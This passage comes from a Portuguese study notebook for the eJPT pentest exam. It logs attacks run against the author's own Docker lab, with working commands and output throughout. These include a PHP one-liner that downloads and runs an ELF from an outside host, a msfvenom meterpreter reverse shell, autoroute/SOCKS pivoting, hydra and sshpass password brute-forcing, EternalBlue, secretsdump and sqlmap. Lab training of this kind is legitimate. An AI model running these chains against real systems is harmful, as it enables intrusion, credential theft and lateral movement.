php -r 'file_put_contents("/tmp/m",file_get_contents("http://172.30.0.1:8899/m.elf"));'
chmod +x /tmp/m && nohup /tmp/m >/dev/null 2>&1 &
# handler: linux/x64/meterpreter/reverse_tcp, LHOST 172.30.0.1, LPORT 4444
# -> [*] Meterpreter session 1 opened (172.30.0.1:4444 -> 172.30.0.2)

# 2) rota (SÓ funciona com meterpreter)
use post/multi/manage/autoroute
set SESSION 1
set SUBNET 172.20.0.0
set NETMASK 255.255.0.0
run
# -> [+] Route added to subnet 172.20.0.0/255.255.0.0 from host's routing table.

# 3) proxy SOCKS
use auxiliary/server/socks_proxy
set SRVHOST 127.0.0.1
set SRVPORT 1080
set VERSION 5
run -j

# 4) provar que passa pelo pivô (essencial)
proxychains4 curl -s http://172.20.0.3:8081/
docker logs pivot-internal | tail -3      # origem = 172.20.0.4  ✅
```

**Prova obtida hoje:** o alvo interno registrou `172.20.0.4` (IP interno do DVWA) — não
`172.20.0.1` (atacante). Sem essa conferência, você não sabe se o pivô funciona.

## As 3 armadilhas que custam tempo (todas medidas)

1. **`autoroute` recusa sessão shell.** `ssh_login`/webshell = shell. Precisa de meterpreter.
2. **`route add` em shell diz "Route added" e não roteia TCP.** Tráfego sai do atacante.
3. **`proxychains` + nmap snap aqui = não injeta.** Use `curl`/`nc` ou scanner do msf.
   (No Kali do exame o nmap é normal — isso é limitação só desta máquina.)

## O que treinar antes de dormir (30 min, se sobrar energia)

1. `bash ~/LIBERTUS/ejpt/pivot_up.sh`
2. Repetir a cadeia acima até o `docker logs` mostrar `172.20.0.4`.
3. Trocar o `socks_proxy` por `portfwd add -L 127.0.0.1 -l 8080 -r 172.20.0.3 -p 8081`
   e abrir `curl http://127.0.0.1:8080`.
4. Derrubar o lab (`... down`) para não deixar porta ocupada.

## Estado dos alvos de treino (12/nov, 11:53)

| Cenário | Alvo | Estado |
|---|---|---|
| A — SMB | 172.28.77.11 / .12 | ✅ religados, 445 aberto |
| B — FTP | 127.0.0.1:2121 | ✅ religado, `msfadmin:msfadmin`, hydra em 1 s |
| C — Web | localhost:8080 / 3000 | ✅ DVWA 200, Juice 200 (WebGoat 8888 fora — `docker compose up -d webgoat`) |
| D — SSH | 127.0.0.1:2222 | ✅ religado, `msfadmin:msfadmin`, `ssh_brute.py` em 0,1 s |
| E — Pivot | lab novo | ✅ **validado ponta a ponta hoje** |


# ADENDO 16/NOV — VÉSPERA DO EXAME: estado medido às 11:15

## Tabela de bolso atualizada (porta aberta → 1º comando, tudo verificado hoje)

| Porta | 1º comando | 2º passo | Ferramenta que FUNCIONA aqui |
|---|---|---|---|
| qualquer | `bash ~/LIBERTUS/ejpt/scan.sh IP` | lê o relatório e segue a tabela | nmap 7.993 |
| 21 | `nmap -p21 -Pn --script ftp-anon,ftp-vsftpd-backdoor IP` | `hydra -L ~/wordlists/user/top-usernames.txt -P ~/wordlists/pass/top1000.txt -t 4 ftp://IP` | hydra FTP ✅ |
| 22 | msf `ssh_login` | `nmap -p22 -Pn --script ssh-brute` | msf ✅ · ssh-brute ✅ · hydra ❌ |
| 80/443/8080 | `curl -si http://IP` + `gobuster dir` | nikto / sqlmap com cookie | gobuster 3.8.2 ✅ |
| 445 | `nmap -p445 -Pn --script smb-vuln-ms17-010,smb-os-discovery IP` | msf `smb_ms17_010` → `ms17_010_eternalblue` | msf 6.4.126 ✅ |
| 3306 | `hydra -L users -P passes mysql://IP` | msf `mysql_login` | hydra mysql ✅ |
| 3389 | msf `rdp_scanner` → `rdp_login` | — | hydra RDP ❌ |
| rede /24 | meterpreter → `autoroute` → `socks_proxy` | `proxychains4 nmap -sT -Pn` | validado 12/nov §H |

## D (22/SSH) — três rotas, ordem de preferência (revalidado hoje)

```bash
# ROTA 1 — Metasploit: é a única que ABRE SESSÃO (melhor para o exame)
msfconsole -q -x "use auxiliary/scanner/ssh/ssh_login; \
 set RHOSTS IP; set USERNAME msfadmin; set PASS_FILE /home/libertus/wordlists/pass/top1000.txt; \
 set STOP_ON_SUCCESS true; set VERBOSE true; run; exit -y"
# Saída real de hoje:
# [+] 127.0.0.1:2222 - Success: 'msfadmin:msfadmin' 'uid=1000(msfadmin) ...'
# [*] SSH session 1 opened (127.0.0.1:40441 -> 127.0.0.1:2222)

# ROTA 2 — nmap ssh-brute: só CONFIRMA a senha (não abre sessão), mas é 1 comando
printf "msfadmin\n"         > ~/LIBERTUS/ejpt/wordlists/ejpt_ssh_users.txt   # TEM que ser em $HOME (snap)
printf "errada\nmsfadmin\n" > ~/LIBERTUS/ejpt/wordlists/ejpt_ssh_pass.txt
nmap -p 22 -Pn --script ssh-brute \
  --script-args userdb=/home/libertus/LIBERTUS/ejpt/wordlists/ejpt_ssh_users.txt,passdb=/home/libertus/LIBERTUS/ejpt/wordlists/ejpt_ssh_pass.txt IP
# -> |     msfadmin:msfadmin - Valid credentials

# ROTA 3 — sshpass em loop (Kali da INE: hidra completo, nem precisa disto)
while read p; do sshpass -p "$p" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=3 \
  msfadmin@IP 'id' 2>/dev/null && echo "SENHA: $p" && break; done < ~/wordlists/pass/top1000.txt
```

**Regra:** hidra NUNCA para SSH nesta máquina (`Compiled without LIBSSH`). Não perder 1 minuto tentando.

## B (21/FTP) — comando e saída reais (hoje, lab oficial)

```bash
printf "errada\nmsfadmin\n" > ~/LIBERTUS/ejpt/wordlists/ejpt_ssh_pass.txt
hydra -l msfadmin -P ~/LIBERTUS/ejpt/wordlists/ejpt_ssh_pass.txt ftp://127.0.0.1:2121 -t 2
# -> [2121][ftp] host: 127.0.0.1   login: msfadmin   password: msfadmin
#   1 of 1 target successfully completed, 1 valid password found
```

Depois de entrar (no Kali): `ftp IP` → `ls -la` → procurar `backup`, `.ssh`, `config.php`.
Anônimo: `ftp anonymous@IP` (senha qualquer) — **na INE isso ainda cai**, testar antes do hydra.

## A (445/SMB) — nuance nova que evita conclusão errada

`smb-vuln-ms17-010` contra **Samba** (nosso 172.28.77.11) não devolve veredito nenhum — nem
VULNERABLE nem NOT. Rodou hoje e a saída foi só `smb-os-discovery: OS: Windows 6.1 (Samba 4.19.9)`.
Só Windows responde o veredito. Consequência prática no exame:

1. Se aparecer `VULNERABLE` → `use exploit/windows/smb/ms17_010_eternalblue` direto.
2. Se **não** aparecer nada → rodar `smb-vuln-ms08-067`, `smb-enum-shares`, e tentar
   `auxiliary/scanner/smb/smb_login` com credencial vazia/guest antes de descartar.

## E (Pivot) — estado do lab hoje

`pivot_up.sh` não foi levantado nesta rodada (economia de recurso: disco em 99%, 1,2 GB livres).
A cadeia está documentada e foi validada em 12/nov (§ acima). Se quiser treinar 30 min antes de dormir:

```bash
bash ~/LIBERTUS/ejpt/pivot_up.sh          # sobe edge + alvo interno
# repetir a cadeia do §H: foothold → autoroute (SÓ meterpreter) → socks_proxy → proxychains4 curl
bash ~/LIBERTUS/ejpt/pivot_up.sh down     # derrubar ao terminar
```

## Estado dos alvos de treino (16/nov, 11:15 — medido, não suposto)

| Cenário | Alvo | Estado hoje |
|---|---|---|
| A — SMB | 172.28.77.11 / .12 | ✅ UP, 445 aberto, `smb-os-discovery` responde |
| B — FTP | 127.0.0.1:2121 | ✅ UP, `msfadmin:msfadmin`, hydra achou em 2 tentativas |
| C — Web | localhost:8080 / 3000 | ✅ DVWA 302 (login), Juice Shop 200, search endpoint 200 |
| D — SSH | 127.0.0.1:2222 | ✅ UP, `msfadmin:msfadmin`, msf abriu sessão e ssh-brute confirmou |
| E — Pivot | lab `pivot_up.sh` | ⏸ parado (subir só se for treinar) |

---

# ADENDO 19/DEZ — SMB1, impacket e o DVWA que quebrou (medido hoje, 11:08–11:20)

## A.1 — Cenário A quando o alvo é SMB1 (o caso que o smbclient 4.19 não cobre)

```
PORTA 445 ABERTA + smbclient -L //IP -N devolve NT_STATUS_CONNECTION_DISCONNECTED
      → NÃO é "sem acesso". É SMB1-only e o cliente do Samba 4.19 não fala SMB1.
```

Comandos, na ordem:

```bash
# 1) confirma que é SMB1 (o nmap diz na cara)
nmap -p 445 --script smb-os-discovery,smb-security-mode,smb-enum-shares IP

# 2) enumera com impacket (fala SMB1)
smbclient-impacket -no-pass guest@IP
#    shares → use <share> → ls → get <arquivo>

# 3) em SMB1 a lista de shares também sai por nmap, sem login
nmap -p 445 --script smb-enum-shares --script-args smbuser=guest,smbpass= IP

# 4) credencial achada? dump de hash com impacket (sem meterpreter)
secretsdump-impacket 'user:senha@IP'
```

Validado hoje em `172.28.77.11`: `shares` devolveu **publico / financeiro / rh / IPC$**
e `ls publico` mostrou `leia-me.txt`.

> **erro que eu mesmo cometi hoje**: `smbclient -m SMB1` → Samba 4.19 responde
> `invalid value 'SMB1'`. Não existe mais esse atalho. O impacket **já estava** em
> `~/venvs/pentest/bin` (71 scripts) — só faltavam os atalhos `~/bin/*-impacket`.

## A.2 — SMB2/SMB3 (o caso normal) — o que muda

`smbclient -L //IP -N` funciona (= anônimo). Se voltar
`Anonymous login successful / tree connect failed: NT_STATUS_ACCESS_DENIED`, é isto:
**o login anônimo entrou, mas a listagem de shares é fechada**. Não é falha de comando —
próximo passo é usuário válido ou `nmap --script smb-enum-shares` (que fala diferente do smbclient).
Medido hoje no `172.28.77.12`.

## A.3 — Cenário C (web): por que o sqlmap dizia "não injetável" no DVWA

O DVWA exige sessão. **Com session cookie (login admin:password, `security=low`), o mesmo
`id=1` deu 3 técnicas em 1 minuto**: boolean-blind, error-based (FLOOR) e UNION (2 colunas),
back-end MariaDB. Ou seja: **coletar sessão primeiro** (navegador → DevTools → cookie, ou
`curl -c/-b`), só depois `sqlmap --cookie="PHPSESSID=...; security=low"`.

## A.4 — O que quebrou no lab hoje e como o `lab_health.py` resolve

Medido às 11:08: `http://localhost:8080` respondia **302 → /setup.php** e `admin:password`
**não logava** (não era senha: era banco ausente). Causa: o **MariaDB do container estava
morto** (o `service mysql start` do entrypoint não subiu) e o banco `dvwa` nunca criado.
Conserto (2 passos, sem root):

```bash
docker exec libertus-dvwa sh -c 'service mysql status || service mysql start'
# abrir http://localhost:8080/setup.php -> "Create / Reset Database"   (ou o script faz):
python3 ~/LIBERTUS/ejpt/lab_health.py
```

Depois: login OK, SQLi page OK. **Faz isso antes de qualquer treino hoje** — não é opcional.

## A.5 — Estado dos alvos (19/dez, 11:20 — medido)

| Cenário | Alvo | Estado |
|---|---|---|
| A — SMB | 172.28.77.11 (SMB1) / .12 (SMB2) / .50 (relayable) | ✅ UP · enum OK via impacket |
| B — FTP | 127.0.0.1:2121 | ✅ UP (`msfadmin:msfadmin`) |
| C — Web | localhost:8080 (DVWA) / 3000 (Juice) | ✅ **DVWA consertado hoje**; Juice 200 |
| D — SSH | 127.0.0.1:2222 | ✅ UP (`msfadmin:msfadmin`) |
| E — Pivot | `pivot_up.sh` | ⏸ parado (subir se for treinar) |

---

# ADENDO 20/DEZ — ESTADO MEDIDO DO LAB (07:50–07:58) + 2 ARMADILHAS DE SINTAXE

Rodado de novo na véspera, em execução real. Lab **estava com SSH/FTP/SMB parados** (containers
exited) e subiu inteiro com `bash lab_up.sh` — sem baixar imagem, sem root.

## Estado às 07:58

| Alvo | Estado | Como medir |
|---|---|---|
| DVWA :8080 | ✅ 302 → login (admin:password) | `curl -s -o /dev/null -w "%{http_code}" localhost:8080` |
| Juice Shop :3000 | ✅ 200 | `curl -s -o /dev/null -w "%{http_code}" localhost:3000` |
| SSH :2222 | ✅ ABERTO (msfadmin:msfadmin) | `nc -z -w2 127.0.0.1 2222` |
| FTP :2121 | ✅ ABERTO — hydra achou `msfadmin:msfadmin` às 07:52 | `hydra -l msfadmin -p msfadmin -s 2121 ftp://127.0.0.1 -f` |
| SMB1 172.28.77.11 | ✅ UP — shares publico / financeiro / rh / IPC$ | `smbclient-impacket -no-pass guest@172.28.77.11` → `shares` |
| SMB2 172.28.77.12 | ✅ UP (anonymous OK, tree connect negado) | `smbclient -L //172.28.77.12 -N` |
| Pivot | ⏸ parado | `bash pivot_up.sh` (se for treinar; disco curto) |
| Disco | ⚠️ **100% usado, 636 MB livres** | `df -h /` |

## Armadilha 1 — `smbclient-impacket` não aceita `//IP/share`

```bash
smbclient-impacket //172.28.77.11/publico
# [-] Connection error (//172.28.77.11/publico:445) Name or service not known   <-- ERRO
```
Ele trata a string toda como hostname. O certo é o formato `user@IP` e o share vira **comando**
dentro do mini-shell:

```bash
smbclient-impacket -no-pass guest@172.28.77.11
# prompt:  shares  ->  use publico  ->  ls  ->  get leia-me.txt
```
Isso é sintaxe de `smbclient` do Samba, não do impacket. Não misturar.

## Armadilha 2 — `--script smb-vuln-ms17-010` calado contra Samba

```
nmap -Pn -p445 --script smb-vuln-ms17-010 172.28.77.11
-> 445/tcp open microsoft-ds      (nada mais — sem "NOT VULNERABLE")
```
Com `-d`: `WARNING: the server appears to be Unix` e
`STATUS_INVALID_HANDLE response received. This system is likely patched.`

Leitura correta: **sem linha "VULNERABLE", não é o alvo** — mas isso *não* é prova de patch, é só
"não confirmei". Em Windows de verdade o script devolve `VULNERABLE (ms17-010)`. O que fecha o
diagnóstico é `nmap -p445 --script smb-security-mode,smb-os-discovery` + versão do SO.

## Resultado dos outros testes do dia (mesma execução)

```
nmap -Pn -p 8080,3000,2222,2121 --version-light 127.0.0.1  -> 4 portas open (http-proxy, ppp, EtherNetIP-1, ccproxy-ftp)
msfconsole -q -x "db_status; exit"                          -> Connected to msf. postgresql
gobuster dir -u http://localhost:8080 -w wordlists/common.txt -> .gitignore, .htpasswd, config, docs, external (200/301/403)
sqlmap -u "localhost:3000/rest/products/search?q=apple" --batch -> "all tested parameters do not appear to be injectable" (correto: app corrigido)
searchsploit eternalblue                                   -> 3 exploits (42031.py, 42315.py, 42030.py)
hydra ftp (2121)                                            -> login: msfadmin  password: msfadmin  (1s)
```

---

# ADENDO 25/DEZ — VÉSPERA: PIVÔ REVALIDADO PONTA A PONTA (19:55–20:00)

Lab subiu do zero: `bash lab_up.sh` → DVWA 302 · Juice 200 · SSH 2222 · FTP 2121 · SMB .11/.12/.50 UP.

## E.1 — Cenário E validado hoje com meterpreter de verdade

Cadeia que rodou (receita para copiar no exame trocando os IPs):

```bash
# 1) foothold meterpreter (no exame vem do exploit/RCE; aqui simulei com o DVWA, que é o host de borda 172.20.0.4)
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=172.20.0.1 LPORT=4445 -f elf -o ~/m.elf
docker cp ~/m.elf libertus-dvwa:/tmp/m && docker exec libertus-dvwa chmod +x /tmp/m

# 2) msfconsole — resource script (o que eu mandei rodar):
#    use multi/handler; set PAYLOAD linux/x64/meterpreter/reverse_tcp; set LHOST 0.0.0.0;
#    set LPORT 4445; set ExitOnSession false; exploit -j
#    → sessão 1 aberta (172.20.0.4)
docker exec -d libertus-dvwa /tmp/m          # dispara o foothold

# 3) rota (SÓ meterpreter; shell não roteia TCP)
use post/multi/manage/autoroute
set SESSION 1
set SUBNET 172.20.0.0
set NETMASK 255.255.0.0
run
route print
# -> 172.20.0.0 /255.255.0.0  Session 1
# -> 172.30.0.0 /255.255.255.0 Session 1   (o autoroute achou as duas redes sozinho)

# 4) proxy
use auxiliary/server/socks_proxy
set SRVPORT 1080
set VERSION 5
run -j

# 5) atacar a rede interna pelo proxy
proxychains4 -q curl -si http://172.20.0.3:8081/
# -> HTTP/1.1 200 OK  |  X-Powered-By: PHP/8.3.35

# 6) PROVA (é isto que fecha questão de pivô)
docker logs pivot-internal
# -> 172.20.0.4:36368 [200]: GET /     <-- origem é o host de borda, não o atacante
```

Lição que vale para a prova: "o curl respondeu 200" não prova nada (o host alcança o alvo direto).
**Prova de pivô = IP de origem no log do alvo = o host de borda.**

Depois de validar: `bash pivot_up.sh down` (libera porta). O lab de pivô fica parado por padrão.

## E.2 — Tabela de bolso do dia (o que medir hoje, 25/dez)

| Porta | Primeiro comando | Ferramenta que funciona AQUI |
|---|---|---|
| 445 | `nmap -p445 -Pn --script smb-os-discovery,smb-vuln-ms17-010,smb-enum-shares IP` | msf 6.4.126 ✅ |
| 21 | `nmap -p21 -Pn --script ftp-anon,ftp-vsftpd-backdoor IP` | hydra FTP ✅ (1 s) |
| 22 | `msf> use auxiliary/scanner/ssh/ssh_login` | msf ✅ · ssh_brute.py ✅ · hydra ❌ |
| 80/443/8080 | `curl -si http://IP` + `gobuster dir -u http://IP -w wordlists/common.txt` | gobuster 3.8.2 ✅ |
| 8080 (login) | `hydra ... http-post-form` só se NÃO houver CSRF token | hydra ✅ com ressalva (mente em CSRF) |
| rede nova | meterpreter → `autoroute` → `socks_proxy` → `proxychains4 curl` | validado hoje ✅ |

## E.3 — Estado dos alvos (25/dez, 20:00)

| Cenário | Alvo | Estado |
|---|---|---|
| A — SMB | 172.28.77.11 (SMB1) / .12 (SMB2) / .50 (relayable) | ✅ UP · shares publico/financeiro/rh/IPC$ via impacket |
| B — FTP | 127.0.0.1:2121 | ✅ UP — hydra achou msfadmin:msfadmin em 1 s |
| C — Web | localhost:8080 (DVWA) / 3000 (Juice) | ✅ DVWA 302, Juice 200 |
| D — SSH | 127.0.0.1:2222 | ✅ UP — ssh_brute.py 0,1 s (msfadmin:msfadmin) |
| E — Pivot | `pivot_up.sh` | ✅ subiu, validado ponta a ponta, e derrubado depois |

## E.4 — Armadilha de shell nova (confirmada hoje)

`john --wordlist=~/...` **não expande o tilde** → `No such file or directory`. Usar caminho
absoluto ou `"$HOME/..."`. Vale para toda flag com `=` (`--wordlist=`, `-w`, `-P`).





